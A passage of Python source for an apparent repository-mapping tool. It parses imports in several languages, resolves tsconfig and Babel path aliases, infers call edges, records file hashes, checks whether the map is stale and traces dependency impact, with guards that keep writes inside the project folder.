    import_patterns: list[re.Pattern[str]]
    if language in {"javascript", "javascript-react", "typescript", "typescript-react"}:
        import_patterns = [
            re.compile(r"\bfrom\s+['\"]([^'\"]+)['\"]"),
            re.compile(r"\brequire\(\s*['\"]([^'\"]+)['\"]\s*\)"),
            re.compile(r"^\s*import\s+['\"]([^'\"]+)['\"]"),
        ]
    elif language == "python":
        import_patterns = [
            re.compile(r"^\s*from\s+([.\w]+)\s+import\s+"),
            re.compile(r"^\s*import\s+([.\w]+)"),
        ]
    elif language in {"swift", "kotlin", "java"}:
        import_patterns = [re.compile(r"^\s*import\s+([\w.]+)")]
    else:
        return []

    edges: list[dict[str, Any]] = []
    seen: set[tuple[str, int]] = set()
    lines = text.splitlines()
    for line_number, line in enumerate(lines, start=1):
        for pattern in import_patterns:
            match = pattern.search(line)
            if not match:
                continue
            specifier = match.group(1)
            identity = (specifier, line_number)
            if identity in seen:
                continue
            seen.add(identity)
            bindings = extract_import_bindings(_import_statement(lines, line_number - 1), language)
            edges.append(
                {
                    "kind": "imports",
                    "from": f"file:{path}",
                    "to": f"module:{specifier}",
                    "specifier": specifier,
                    "path": path,
                    "line": line_number,
                    "language": language,
                    "bindings": bindings,
                    "resolved": False,
                    "confidence": "exact",
                    "analyzer": "lexical-imports@1",
                }
            )
            break
    return edges


def _import_statement(lines: list[str], index: int) -> str:
    """The statement that ends on this line, joined when it was written over several lines."""
    start = re.compile(r"^\s*(import|export|const|let|var)\b")
    if start.match(lines[index]):
        return lines[index]
    statement = [lines[index]]
    for line in reversed(lines[max(0, index - IMPORT_STATEMENT_LINES):index]):
        line = re.sub(r"//.*$|/\*.*?\*/", " ", line)
        if line.rstrip().endswith(";"):
            break  # an earlier statement; this one does not start with a keyword
        statement.append(line)
        if start.match(line):
            return " ".join(reversed(statement))
    return lines[index]


def extract_import_bindings(line: str, language: str) -> list[dict[str, str]]:
    bindings: list[dict[str, str]] = []
    if language in {"javascript", "javascript-react", "typescript", "typescript-react"}:
        from_match = re.search(r"^\s*import\s+(.+?)\s+from\s+['\"]", line)
        if from_match:
            clause = re.sub(r"^type\s+", "", from_match.group(1).strip())
            named_match = re.search(r"\{([^}]*)\}", clause)
            if named_match:
                for item in named_match.group(1).split(","):
                    parts = re.split(r"\s+as\s+", re.sub(r"^type\s+(?!as\b)", "", item.strip()))
                    if parts and parts[0]:
                        bindings.append(
                            {
                                "imported": parts[0],
                                "local": parts[-1],
                            }
                        )
            namespace_match = re.search(r"\*\s+as\s+([A-Za-z_$][\w$]*)", clause)
            if namespace_match:
                bindings.append(
                    {"imported": "*", "local": namespace_match.group(1)}
                )
            default_clause = clause.split(",", 1)[0].strip()
            if default_clause and not default_clause.startswith(("{", "*")):
                bindings.append({"imported": "default", "local": default_clause})
        require_named = re.search(
            r"\{([^}]*)\}\s*=\s*require\(\s*['\"]", line
        )
        if require_named:
            for item in require_named.group(1).split(","):
                parts = [part.strip() for part in item.split(":", 1)]
                if parts and parts[0]:
                    bindings.append({"imported": parts[0], "local": parts[-1]})

    elif language == "python":
        from_match = re.search(r"^\s*from\s+[.\w]+\s+import\s+(.+)$", line)
        if from_match:
            clause = from_match.group(1).strip().strip("()")
            for item in clause.split(","):
                parts = re.split(r"\s+as\s+", item.strip())
                if parts and parts[0] and parts[0] != "*":
                    bindings.append({"imported": parts[0], "local": parts[-1]})

    unique = {(item["imported"], item["local"]): item for item in bindings}
    return [unique[key] for key in sorted(unique)]


def _unique_existing(candidates: list[str], file_paths: set[str]) -> str | None:
    existing = sorted({candidate for candidate in candidates if candidate in file_paths})
    return existing[0] if len(existing) == 1 else None


def _without_comments(text: str) -> str:
    """JavaScript or JSON source without its comments; quoted text is left alone."""
    return re.sub(
        r"(\"(?:\\.|[^\"\\\n])*\"|'(?:\\.|[^'\\\n])*')|//[^\n]*|/\*.*?\*/",
        lambda match: match.group(1) or " ", text, flags=re.DOTALL,
    )


# (pattern with at most one `*`, folders or files it stands for)
ImportAlias = tuple[str, list[str]]


def _tsconfig_aliases(text: str, folder: str) -> list[ImportAlias]:
    text = re.sub(r"(\"(?:\\.|[^\"\\])*\")|,(?=\s*[}\]])", lambda match: match.group(1) or "", _without_comments(text))
    data = json.loads(text)
    options = data.get("compilerOptions") if isinstance(data, dict) else None
    if not isinstance(options, dict):
        return []
    base_url = options.get("baseUrl")
    root = posixpath.join(folder, base_url if isinstance(base_url, str) else "")
    paths = options.get("paths")
    aliases = [
        (pattern, [posixpath.normpath(posixpath.join(root, target)) for target in targets if isinstance(target, str)])
        for pattern, targets in (paths.items() if isinstance(paths, dict) else ())
        if isinstance(targets, list)
    ]
    if isinstance(base_url, str):
        aliases.append(("*", [posixpath.normpath(posixpath.join(root, "*"))]))
    return aliases


def _babel_aliases(text: str, folder: str) -> list[ImportAlias]:
    """`alias` and `root` of babel-plugin-module-resolver, where they are plain text."""
    text = _without_comments(text)
    if "module-resolver" not in text:
        return []
    aliases: list[ImportAlias] = []
    for block in re.findall(r"\balias['\"]?\s*:\s*\{([^{}]*)\}", text):
        for quoted, plain, target in re.findall(
            r"(?:['\"]([^'\"\n]+)['\"]|([\w$]+))\s*:\s*['\"](\.[^'\"\n]*)['\"]", block
        ):
            name, target = (quoted or plain).rstrip("/"), posixpath.normpath(posixpath.join(folder, target))
            if not name.startswith("^"):  # a regular expression
                aliases += [(name, [target]), (f"{name}/*", [f"{target}/*"])]
    for block in re.findall(r"\broot['\"]?\s*:\s*\[([^\]]*)\]", text):
        roots = re.findall(r"['\"](\.[^'\"\n]*)['\"]", block)
        aliases.append(("*", [posixpath.normpath(posixpath.join(folder, root, "*")) for root in roots]))
    return aliases


class ImportAliases:
    """Short import paths (`@/services/pay`) declared in tsconfig, jsconfig or Babel files."""

    def __init__(self, project: Path) -> None:
        self.project = project
        self._by_folder: dict[str, list[ImportAlias]] = {}

    def _declared_in(self, folder: str) -> list[ImportAlias]:
        if folder in self._by_folder:
            return self._by_folder[folder]
        aliases: list[ImportAlias] = []
        try:
            names = sorted(os.listdir(self.project / folder), key=lambda name: (len(name), name))
        except OSError:
            names = []
        for name in names:
            read = _tsconfig_aliases if TS_CONFIG_FILE.match(name) else (
                _babel_aliases if BABEL_CONFIG_FILE.match(name) else None
            )
            relative = posixpath.join(folder, name)
            if read is None or not _safe_repository_path(self.project, relative):
                continue
            try:
                aliases += read((self.project / relative).read_text(encoding="utf-8-sig"), folder)
            except (OSError, ValueError):
                continue
        self._by_folder[folder] = aliases
        return aliases

    def lookup(self, importer_path: str, specifier: str) -> tuple[list[str], bool]:
        """Project paths the import may stand for, best first, and whether it is surely local."""
        found: list[str] = []
        local = specifier.startswith(("@/", "~/"))
        folder = posixpath.dirname(importer_path)
        while True:
            matches: list[tuple[int, list[str]]] = []
            for pattern, targets in self._declared_in(folder):
                prefix, star, suffix = pattern.partition("*")
                if not star and specifier == pattern:
                    matches.append((len(specifier) + 1, targets))
                elif (
                    star and len(specifier) > len(prefix) + len(suffix)
                    and specifier.startswith(prefix) and specifier.endswith(suffix)
                ):
                    rest = specifier[len(prefix):len(specifier) - len(suffix)]
                    matches.append((len(prefix), [target.replace("*", rest, 1) for target in targets]))
                else:
                    continue
                local = local or pattern != "*"
            for _length, targets in sorted(matches, key=lambda match: -match[0]):
                found.extend(posixpath.normpath(target) for target in targets)
            if not folder:
                return list(dict.fromkeys(found)), local
            folder = posixpath.dirname(folder)


def _js_module_files(base: str, importer_path: str, file_paths: set[str]) -> list[str]:
    """Files an import of `base` can load: one, or one for each platform."""
    if base in file_paths:
        return [base]
    own = PurePosixPath(PurePosixPath(importer_path).stem).suffix
    platforms = PLATFORM_SUFFIXES if own not in PLATFORM_SUFFIXES or own == ".native" else (
        (own,) if own == ".web" else (own, ".native")
    )
    stem, suffix = posixpath.splitext(base)
    for name, suffixes in (
        (base, JS_RESOLUTION_SUFFIXES),
        (stem, COMPILED_SUFFIXES.get(suffix, ())),
        (posixpath.normpath(f"{base}/index"), JS_RESOLUTION_SUFFIXES),
    ):
        found = {
            _unique_existing([f"{name}{platform}{ending}" for ending in suffixes], file_paths)
            for platform in ("", *platforms)
        }
        if found != {None}:
            return sorted(path for path in found if path)
    return []


def resolve_import_targets(
    importer_path: str, specifier: str, language: str, file_paths: set[str], aliases: ImportAliases | None = None
) -> list[str]:
    if language in {"javascript", "javascript-react", "typescript", "typescript-react"}:
        if specifier.startswith("."):
            bases = [posixpath.normpath(posixpath.join(posixpath.dirname(importer_path), specifier))]
        else:
            bases = aliases.lookup(importer_path, specifier)[0] if aliases else []
        for base in bases:
            found = _js_module_files(base, importer_path, file_paths)
            if found:
                return found
        return []
    target = _resolve_module_name(importer_path, specifier, language, file_paths)
    return [target] if target else []


class ProjectFiles(set):  # type: ignore[type-arg]
    """The files of a project, with those a dotted module name can mean found by its last part."""

    _by_name: dict[str, list[str]] | None = None

    @classmethod
    def of(cls, file_paths: set[str]) -> ProjectFiles:
        return file_paths if isinstance(file_paths, cls) else cls(file_paths)

    def named(self, name: str) -> list[str]:
        if self._by_name is None:
            self._by_name = {}
            for path in self:
                folder, _, file_name = path.rpartition("/")
                stem, _, suffix = file_name.rpartition(".")
                if suffix in ("py", "kt", "java"):
                    self._by_name.setdefault(stem, []).append(path)
                    if file_name == "__init__.py":  # `import shop` as well as `import shop.__init__`
                        self._by_name.setdefault(folder.rpartition("/")[2], []).append(path)
        return self._by_name.get(name, [])


def _resolve_module_name(
    importer_path: str, specifier: str, language: str, file_paths: set[str]
) -> str | None:
    same_name = ProjectFiles.of(file_paths).named(specifier.rpartition(".")[2])
    importer_parent = PurePosixPath(importer_path).parent.as_posix()

    if language == "python":
        leading_dots = len(specifier) - len(specifier.lstrip("."))
        module = specifier[leading_dots:]
        if leading_dots:
            base_parent = importer_parent
            for _ in range(max(0, leading_dots - 1)):
                base_parent = posixpath.dirname(base_parent)
            module_path = module.replace(".", "/")
            base = posixpath.normpath(
                posixpath.join(base_parent, module_path) if module_path else base_parent
            )
            return _unique_existing(
                [f"{base}.py", f"{base}/__init__.py"], file_paths
            )

        module_path = specifier.replace(".", "/")
        exact = _unique_existing(
            [f"{module_path}.py", f"{module_path}/__init__.py"], file_paths
        )
        if exact:
            return exact
        suffixes = (f"/{module_path}.py", f"/{module_path}/__init__.py")
        return _unique_existing(
            [path for path in same_name if path.endswith(suffixes)], file_paths
        )

    if language in {"kotlin", "java"}:
        module_path = specifier.replace(".", "/")
        suffixes = (f"/{module_path}.kt", f"/{module_path}.java")
        candidates = [
            path
            for path in same_name
            if path in {f"{module_path}.kt", f"{module_path}.java"}
            or path.endswith(suffixes)
        ]
        return _unique_existing(candidates, file_paths)
    return None


def _python_member_names(edge: dict[str, Any]) -> list[tuple[str, dict[str, str]]]:
    """`from src.pay import core` may import the module `src.pay.core`: its name, and the binding."""
    specifier = edge["specifier"]
    return [
        (specifier + ("" if specifier.endswith(".") else ".") + binding["imported"], binding)
        for binding in edge.get("bindings", []) if binding["imported"] != specifier  # not `import src.pay`
    ]


def resolve_import_edges(
    edges: list[dict[str, Any]], file_paths: set[str], aliases: ImportAliases | None = None
) -> tuple[list[dict[str, Any]], list[dict[str, Any]]]:
    resolved_edges: list[dict[str, Any]] = []
    gaps: list[dict[str, Any]] = []
    file_paths = ProjectFiles.of(file_paths)  # one index for all of them
    for edge in edges:
        if edge.get("kind") != "imports":
            resolved_edges.append(edge)
            continue
        language = edge.get("language", "")
        specifier = edge["specifier"]
        targets = [
            (path, edge) for path in resolve_import_targets(edge["path"], specifier, language, file_paths, aliases)
        ]
        members = [
            (path, {**edge, "specifier": name, "bindings": [{"imported": "*", "local": binding["local"]}]})
            for name, binding in (_python_member_names(edge) if language == "python" else [])
            for path in resolve_import_targets(edge["path"], name, language, file_paths)
        ]
        resolved_edges.extend(
            {
                **source,
                "to": f"file:{path}",
                "resolved": True,
                "confidence": "inferred",
                "analyzer": "static-import-resolver@1",
            }
            for path, source in targets + members
        )
        if targets:
            continue
        resolved_edges.append(edge)
        if not members and (
            specifier.startswith(".") or (aliases is not None and aliases.lookup(edge["path"], specifier)[1])
        ):
            gaps.append(
                {
                    "code": "unresolved-local-import",
                    "path": edge["path"],
                    "line": edge["line"],
                    "specifier": edge["specifier"],
                }
            )
    return resolved_edges, gaps


def extract_call_sites(
    text: str, path: str, symbols: list[dict[str, Any]]
) -> list[dict[str, Any]]:
    declarations = {(symbol["name"], symbol["line"]) for symbol in symbols}
    calls: list[dict[str, Any]] = []
    for line_number, line in enumerate(text.splitlines(), start=1):
        for match in CALL_PATTERN.finditer(line):
            name = match.group(1)
            if name in CALL_KEYWORDS or (name, line_number) in declarations:
                continue
            calls.append(
                {
                    "name": name,
                    "path": path,
                    "line": line_number,
                    "column": match.start(1),
                }
            )
    return calls


def _caller_symbol(
    symbols: list[dict[str, Any]], line: int, column: int
) -> tuple[str, str]:
    same_line = [symbol for symbol in symbols if symbol["line"] == line]
    if same_line:
        caller = max(same_line, key=lambda symbol: symbol["column"])
        return caller["id"], "same-line-declaration"
    preceding = [
        symbol
        for symbol in symbols
        if symbol["line"] < line and symbol["column"] < column
    ]
    if not preceding:
        return "", "file"
    caller = max(preceding, key=lambda symbol: (symbol["line"], symbol["column"]))
    return caller["id"], "nearest-containing-indentation"


def build_call_edges(
    source_texts: dict[str, str],
    symbols_by_path: dict[str, list[dict[str, Any]]],
    import_edges: list[dict[str, Any]],
) -> tuple[list[dict[str, Any]], list[dict[str, Any]]]:
    imported_symbols: dict[str, list[tuple[str, str, str]]] = {}
    for edge in import_edges:
        if edge.get("kind") == "imports" and edge.get("resolved"):
            imported_path = str(edge["to"]).removeprefix("file:")
            for binding in edge.get("bindings", []):
                imported_symbols.setdefault(edge["path"], []).append(
                    (binding["local"], binding["imported"], imported_path)
                )

    call_edges: list[dict[str, Any]] = []
    ambiguity_counts: dict[str, int] = {}
    for path, text in source_texts.items():
        local_symbols = symbols_by_path.get(path, [])
        for call in extract_call_sites(text, path, local_symbols):
            name = call["name"]
            candidates = [symbol for symbol in local_symbols if symbol["name"] == name]
            evidence = "same-file-symbol"
            if not candidates:
                candidates = [
                    symbol
                    for local_name, imported_name, imported_path in imported_symbols.get(
                        path, []
                    )
                    for symbol in symbols_by_path.get(imported_path, [])
                    if local_name == name and symbol["name"] == imported_name
                ]
                evidence = "resolved-import-symbol"
            unique_targets = {candidate["id"]: candidate for candidate in candidates}
            if len(unique_targets) != 1:
                if len(unique_targets) > 1:
                    ambiguity_counts[path] = ambiguity_counts.get(path, 0) + 1
                continue
            target = next(iter(unique_targets.values()))
            caller_id, caller_evidence = _caller_symbol(
                local_symbols, call["line"], call["column"]
            )
            call_edges.append(
                {
                    "kind": "calls",
                    "from": caller_id or f"file:{path}",
                    "to": target["id"],
                    "name": name,
                    "path": path,
                    "line": call["line"],
                    "column": call["column"],
                    "resolved": True,
                    "evidence": evidence,
                    "caller_evidence": caller_evidence,
                    "confidence": "inferred",
                    "analyzer": "lexical-call-resolver@1",
                }
            )

    gaps = [
        {"code": "ambiguous-call-targets", "path": path, "count": count}
        for path, count in sorted(ambiguity_counts.items())
    ]
    return call_edges, gaps


def _optional_profile(project: Path) -> tuple[dict[str, Any] | None, list[dict[str, str]]]:
    profile_path = project / PROFILE_RELATIVE_PATH
    if not profile_path.exists():
        return None, []
    try:
        return load_profile(project), []
    except ProfileError as exc:
        return None, [{"code": "invalid-profile", "message": str(exc)}]


def build_application_map(project: Path) -> dict[str, Any]:
    project = project.expanduser().resolve()
    files, inventory_source = repository_files(project)
    profile, gaps = _optional_profile(project)
    nodes: list[dict[str, Any]] = []
    edges: list[dict[str, Any]] = []
    source_texts: dict[str, str] = {}
    symbols_by_path: dict[str, list[dict[str, Any]]] = {}
    content_hash = hashlib.sha256()

    git_commit = None
    try:
        commit_lines = git_output(project, ["rev-parse", "HEAD"])
        if commit_lines:
            git_commit = commit_lines[0]
    except Exception:
        pass

    for relative in files:
        if not _safe_repository_path(project, relative):
            continue
        source_path = project / relative
        if source_path.is_symlink():
            try:
                link_target = os.readlink(source_path)
            except OSError as exc:
                gaps.append(
                    {"code": "unreadable-symlink", "path": relative, "message": str(exc)}
                )
                continue
            nodes.append(
                {
                    "id": f"file:{relative}",
                    "kind": "file",
                    "path": relative,
                    "role": "symlink",
                    "language": None,
                    "bytes": len(link_target.encode("utf-8", errors="surrogateescape")),
                    "content_sha256": hashlib.sha256(
                        link_target.encode("utf-8", errors="surrogateescape")
                    ).hexdigest(),
                    "confidence": "exact",
                    "analyzer": "generic-inventory@1",
                }
            )
            gaps.append({"code": "symlink-content-not-followed", "path": relative})
            continue
        try:
            raw = source_path.read_bytes()
        except OSError as exc:
            gaps.append({"code": "unreadable-file", "path": relative, "message": str(exc)})
            continue
        digest = _content_hash([raw])
        content_hash.update(relative.encode("utf-8", errors="surrogateescape"))
        content_hash.update(b"\0")
        content_hash.update(digest.encode("ascii"))
        language = LANGUAGE_BY_SUFFIX.get(source_path.suffix.lower())
        role = infer_role(relative)
        nodes.append(
            {
                "id": f"file:{relative}",
                "kind": "file",
                "path": relative,
                "role": role,
                "language": language,
                "bytes": len(raw),
                "content_sha256": digest,
                "confidence": "exact",
                "analyzer": "generic-inventory@1",
            }
        )

        if role != "source" or language is None:
            continue
        if len(raw) > MAX_INDEXED_SOURCE_BYTES:
            gaps.append(
                {
                    "code": "source-too-large",
                    "path": relative,
                    "bytes": len(raw),
                }
            )
            continue
        try:
            text = raw.decode("utf-8")
        except UnicodeDecodeError:
            gaps.append({"code": "non-utf8-source", "path": relative})
            continue
        symbols = extract_symbols(text, language, relative)
        source_texts[relative] = text
        symbols_by_path[relative] = symbols
        nodes.extend(symbols)
        edges.extend(
            {
                "kind": "contains",
                "from": f"file:{relative}",
                "to": symbol["id"],
                "path": relative,
                "line": symbol["line"],
                "confidence": "exact",
                "analyzer": "generic-inventory@1",
            }
            for symbol in symbols
        )
        edges.extend(extract_imports(text, language, relative))

    file_paths = {
        node["path"] for node in nodes if node.get("kind") == "file"
    }
    edges, import_gaps = resolve_import_edges(edges, file_paths, ImportAliases(project))
    gaps.extend(import_gaps)
    call_edges, call_gaps = build_call_edges(source_texts, symbols_by_path, edges)
    edges.extend(call_edges)
    gaps.extend(call_gaps)

    if profile is not None:
        for feature in profile["features"]:
            feature_id = f"feature:{feature['id']}"
            nodes.append(
                {
                    "id": feature_id,
                    "kind": "feature",
                    "name": feature["id"],
                    "confidence": "curated",
                    "analyzer": "application-profile@1",
                }
            )
            for node in nodes:
                if node.get("kind") != "file":
                    continue
                matched_pattern = next(
                    (
                        pattern
                        for pattern in feature["triggers"]
                        if path_matches(node["path"], pattern)
                    ),
                    None,
                )
                if matched_pattern:
                    edges.append(
                        {
                            "kind": "feature-owns",
                            "from": feature_id,
                            "to": node["id"],
                            "path": node["path"],
                            "evidence": matched_pattern,
                            "confidence": "curated",
                            "analyzer": "application-profile@1",
                        }
                    )

    kind_counts: dict[str, int] = {}
    language_counts: dict[str, int] = {}
    edge_counts: dict[str, int] = {}
    for node in nodes:
        kind_counts[node["kind"]] = kind_counts.get(node["kind"], 0) + 1
        language = node.get("language")
        if node["kind"] == "file" and language:
            language_counts[language] = language_counts.get(language, 0) + 1
    for edge in edges:
        edge_counts[edge["kind"]] = edge_counts.get(edge["kind"], 0) + 1

    return {
        "schema_version": MAP_SCHEMA_VERSION,
        "generator": "context-guardian@1",
        "generated_at": datetime.now(timezone.utc).isoformat(),
        "git_commit": git_commit,
        "project_root": ".",
        "project_content_sha256": content_hash.hexdigest(),
        "inventory_source": inventory_source,
        "profile_app_id": profile["app_id"] if profile else None,
        "profile_sha256": _hash_file(project / PROFILE_RELATIVE_PATH),
        "summary": {
            "repository_file_count": len(files),
            "indexed_node_count": len(nodes),
            "indexed_edge_count": len(edges),
            "gap_count": len(gaps),
            "node_kinds": dict(sorted(kind_counts.items())),
            "edge_kinds": dict(sorted(edge_counts.items())),
            "languages": dict(sorted(language_counts.items())),
        },
        "nodes": sorted(nodes, key=lambda item: item["id"]),
        "edges": sorted(
            edges,
            key=lambda item: (
                item["kind"],
                item["from"],
                item["to"],
                item.get("line", 0),
            ),
        ),
        "coverage_gaps": sorted(
            gaps,
            key=lambda item: (item["code"], item.get("path", ""), item.get("message", "")),
        ),
    }


def project_write_path(project: Path, path: Path) -> Path:
    """Resolve a path about to be written or deleted, and refuse to leave the project.

    A repository can contain symlinks: `.app-context/runs -> ~/Documents` would
    otherwise make run bookkeeping write into, and prune old files from, a
    directory outside the project. Every write and delete goes through here.
    """
    root = project.expanduser().resolve()
    candidate = path if path.is_absolute() else root / path
    resolved = candidate.expanduser().resolve()
    try:
        resolved.relative_to(root)
    except ValueError as exc:
        raise MapError(f"refusing to write outside the project: {candidate} resolves to {resolved}") from exc
    return resolved


def _inside_project(project: Path, output: Path) -> Path:
    project = project.expanduser().resolve()
    resolved = output if output.is_absolute() else project / output
    resolved = resolved.expanduser().resolve()
    try:
        resolved.relative_to(project)
    except ValueError as exc:
        raise MapError(f"map output must stay inside project: {resolved}") from exc
    return resolved


def write_application_map(
    project: Path,
    data: dict[str, Any],
    output: Path = MAP_RELATIVE_PATH,
) -> Path:
    destination = _inside_project(project, output)
    _write_json_atomic(destination, data, compact=True)
    return destination


def load_application_map(project: Path, source: Path) -> dict[str, Any]:
    map_path = _inside_project(project, source)
    if not map_path.is_file():
        raise MapError(
            f"application map not found: {map_path}. To build it, run: {engine_command('build-map', project)}"
        )
    try:
        data = json.loads(map_path.read_text(encoding="utf-8"))
    except (OSError, ValueError) as exc:
        raise MapError(
            f"cannot read application map: {_read_problem(exc)}. To rebuild it, run: "
            f"{engine_command('build-map', project)}"
        ) from exc
    if not isinstance(data, dict) or data.get("schema_version") != MAP_SCHEMA_VERSION:
        raise MapError(f"application map schema_version must be {MAP_SCHEMA_VERSION}")
    if not isinstance(data.get("nodes"), list) or not isinstance(data.get("edges"), list):
        raise MapError("application map nodes and edges must be arrays")
    return data


def check_map_freshness(project: Path, map_data: dict[str, Any]) -> dict[str, Any]:
    project = project.expanduser().resolve()
    if not project.is_dir():
        return {
            "status": "unverified",
            "is_fresh": True,
            "generated_at": map_data.get("generated_at"),
            "map_commit": map_data.get("git_commit"),
            "current_commit": None,
            "stale_reasons": [],
            "added_files_count": 0,
            "added_files": [],
            "added_files_truncated": False,
            "deleted_files_count": 0,
            "deleted_files": [],
            "deleted_files_truncated": False,
            "modified_files_count": 0,
            "modified_files": [],
            "modified_files_truncated": False,
        }

    current_files, _ = repository_files(project)
    current_files_set = set(current_files)

    mapped_file_nodes = {
        node["path"]: node.get("content_sha256")
        for node in map_data.get("nodes", [])
        if node.get("kind") == "file" and node.get("path")
        and (node["path"] in current_files_set or _safe_repository_path(project, node["path"]))
    }
    mapped_files_set = set(mapped_file_nodes.keys())

    added_files = sorted(current_files_set - mapped_files_set)
    deleted_files = sorted(
        (mapped_files_set - current_files_set)
        | {p for p in mapped_files_set if not (project / p).exists()}
    )

    modified_files: list[str] = []
    for path_str in sorted(current_files_set & mapped_files_set):
        target_path = project / path_str
        if not target_path.exists():
            continue
        current_sha = _hash_file(target_path)  # `repository_files` has vetted the path
        if current_sha and mapped_file_nodes.get(path_str) and current_sha != mapped_file_nodes.get(path_str):
            modified_files.append(path_str)

    current_commit = None
    try:
        commit_lines = git_output(project, ["rev-parse", "HEAD"])
        if commit_lines:
            current_commit = commit_lines[0]
    except Exception:
        pass

    map_commit = map_data.get("git_commit")
    stale_reasons: list[str] = []

    if added_files:
        stale_reasons.append(f"{len(added_files)} file(s) added")
    if deleted_files:
        stale_reasons.append(f"{len(deleted_files)} file(s) deleted")
    if modified_files:
        stale_reasons.append(f"{len(modified_files)} file(s) modified")
    # A commit alone changes nothing the map describes. The profile does: it says
    # which feature owns a file. Maps of earlier versions do not record it.
    if map_data.get("profile_sha256", False) not in (False, _hash_file(project / PROFILE_RELATIVE_PATH)):
        stale_reasons.append("profile changed")

    is_fresh = len(stale_reasons) == 0

    return {
        "status": "fresh" if is_fresh else "stale",
        "is_fresh": is_fresh,
        "generated_at": map_data.get("generated_at"),
        "map_commit": map_commit,
        "current_commit": current_commit,
        "stale_reasons": stale_reasons,
        "added_files_count": len(added_files),
        "added_files": added_files[:REPORT_PATH_LIMIT],
        "added_files_truncated": len(added_files) > REPORT_PATH_LIMIT,
        "deleted_files_count": len(deleted_files),
        "deleted_files": deleted_files[:REPORT_PATH_LIMIT],
        "deleted_files_truncated": len(deleted_files) > REPORT_PATH_LIMIT,
        "modified_files_count": len(modified_files),
        "modified_files": modified_files[:REPORT_PATH_LIMIT],
        "modified_files_truncated": len(modified_files) > REPORT_PATH_LIMIT,
    }


def refresh_application_map(
    project: Path,
    existing_map: dict[str, Any],
    changed_paths: list[str] | None = None,
    *,
    freshness: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """`freshness` saves comparing every file again when the caller has just done so."""
    project = project.expanduser().resolve()
    freshness = freshness or check_map_freshness(project, existing_map)

    if changed_paths is not None:
        target_changes = {p.replace("\\", "/") for p in changed_paths
                          if _safe_repository_path(project, p)}
    else:
        target_changes = (
            set(freshness["modified_files"])
            | set(freshness["added_files"])
            | set(freshness["deleted_files"])
        )

    if freshness["is_fresh"] and not target_changes:
        return existing_map

    refreshed = build_application_map(project)
    refreshed["summary"]["refreshed_files_count"] = len(target_changes)
    return refreshed


def query_application_map(
    data: dict[str, Any], *, paths: list[str], symbols: list[str]
) -> dict[str, Any]:
    matched_ids = matching_node_ids(data, paths=paths, symbols=symbols)
    normalized_paths = {path.replace("\\", "/") for path in paths}

    related_edges = [
        edge
        for edge in data["edges"]
        if edge.get("from") in matched_ids or edge.get("to") in matched_ids
    ]
    related_ids = set(matched_ids)
    for edge in related_edges:
        related_ids.add(edge["from"])
        related_ids.add(edge["to"])
    related_nodes = [node for node in data["nodes"] if node["id"] in related_ids]

    return {
        "status": "ok",
        "schema_version": MAP_SCHEMA_VERSION,
        "query": {"paths": sorted(normalized_paths), "symbols": sorted(symbols)},
        "matched_id_count": len(matched_ids),
        "node_count": len(related_nodes),
        "nodes": related_nodes[:MAP_QUERY_LIMIT],
        "nodes_truncated": len(related_nodes) > MAP_QUERY_LIMIT,
        "edge_count": len(related_edges),
        "edges": related_edges[:MAP_QUERY_LIMIT],
        "edges_truncated": len(related_edges) > MAP_QUERY_LIMIT,
    }


def matching_node_ids(
    data: dict[str, Any], *, paths: list[str], symbols: list[str]
) -> set[str]:
    normalized_paths = {path.replace("\\", "/") for path in paths}
    lowered_symbols = {symbol.casefold() for symbol in symbols}
    matched_ids: set[str] = set()
    for node in data["nodes"]:
        if node.get("path") in normalized_paths:
            matched_ids.add(node["id"])
        if lowered_symbols and str(node.get("name", "")).casefold() in lowered_symbols:
            matched_ids.add(node["id"])
    return matched_ids


def _impact_transitions(
    edge: dict[str, Any], direction: str
) -> list[tuple[str, str, str]]:
    source = edge.get("from")
    target = edge.get("to")
    if not isinstance(source, str) or not isinstance(target, str):
        return []
    kind = edge.get("kind")
    if kind == "contains":
        return [
            (source, target, "contains"),
            (target, source, "contained-by"),
        ]
    if kind == "feature-owns":
        if direction == "dependents":
            return [(target, source, "owned-by-feature")]
        if direction == "dependencies":
            return [(source, target, "feature-contains")]
        return [
            (source, target, "feature-contains"),
            (target, source, "owned-by-feature"),
        ]
    if direction == "dependents":
        return [(target, source, f"reverse-{kind}")]
    if direction == "dependencies":
        return [(source, target, str(kind))]
    return [
        (source, target, str(kind)),
        (target, source, f"reverse-{kind}"),
    ]


def traverse_impact(
    data: dict[str, Any],
    seeds: set[str],
    *,
    depth: int,
    direction: str,
    edge_kinds: list[str] | None,
    limit: int | None = None,
) -> dict[str, Any]:
    """Breadth-first impact of `seeds`, with every result.

    Callers that decide something (which features a change reaches) use this
    directly; output limits belong to whoever prints a list. `limit` bounds the
    nodes reached, not the seeds: a change with thousands of symbols of its own
    must not use up the room for the code that depends on it.
    """
    if depth < 0 or depth > MAX_IMPACT_DEPTH:
        raise MapError(f"impact depth must be between 0 and {MAX_IMPACT_DEPTH}")
    if direction not in {"dependents", "dependencies", "both"}:
        raise MapError("impact direction must be dependents, dependencies, or both")
    selected_kinds = set(edge_kinds or DEFAULT_IMPACT_EDGE_KINDS)
    if not selected_kinds or any(not isinstance(kind, str) or not kind for kind in selected_kinds):
        raise MapError("impact edge kinds must be non-empty strings")

    node_by_id = {node["id"]: node for node in data["nodes"]}
    adjacency: dict[str, list[tuple[str, int, str]]] = {}
    for edge_index, edge in enumerate(data["edges"]):
        if edge.get("kind") not in selected_kinds:
            continue
        for source, target, relation in _impact_transitions(edge, direction):
            if source not in node_by_id or target not in node_by_id:
                continue
            adjacency.setdefault(source, []).append((target, edge_index, relation))
    for transitions in adjacency.values():
        transitions.sort(key=lambda item: (item[0], item[2], item[1]))

    hops = {seed: 0 for seed in seeds}
    reasons: dict[str, list[dict[str, Any]]] = {seed: [] for seed in seeds}
    queue = sorted(seeds)
    queue_index = 0
    used_edge_indexes: set[int] = set()
    traversal_truncated = False
    while queue_index < len(queue):
        current = queue[queue_index]
        queue_index += 1
        current_hop = hops[current]
        if current_hop >= depth:
            continue
        for target, edge_index, relation in adjacency.get(current, []):
            target_hop = current_hop + 1
            reason = {
                "from": current,
                "edge_kind": data["edges"][edge_index].get("kind"),
                "relation": relation,
            }
            if target not in hops:
                if limit is not None and len(hops) - len(seeds) >= limit:
                    traversal_truncated = True
                    continue
                hops[target] = target_hop
                reasons[target] = [reason]
                used_edge_indexes.add(edge_index)
                queue.append(target)
            elif hops[target] == target_hop:
                if reason not in reasons[target] and len(reasons[target]) < 5:
                    reasons[target].append(reason)
                used_edge_indexes.add(edge_index)

    return {
        "nodes": node_by_id,
        "hops": hops,
        "reasons": reasons,
        "edge_indexes": used_edge_indexes,
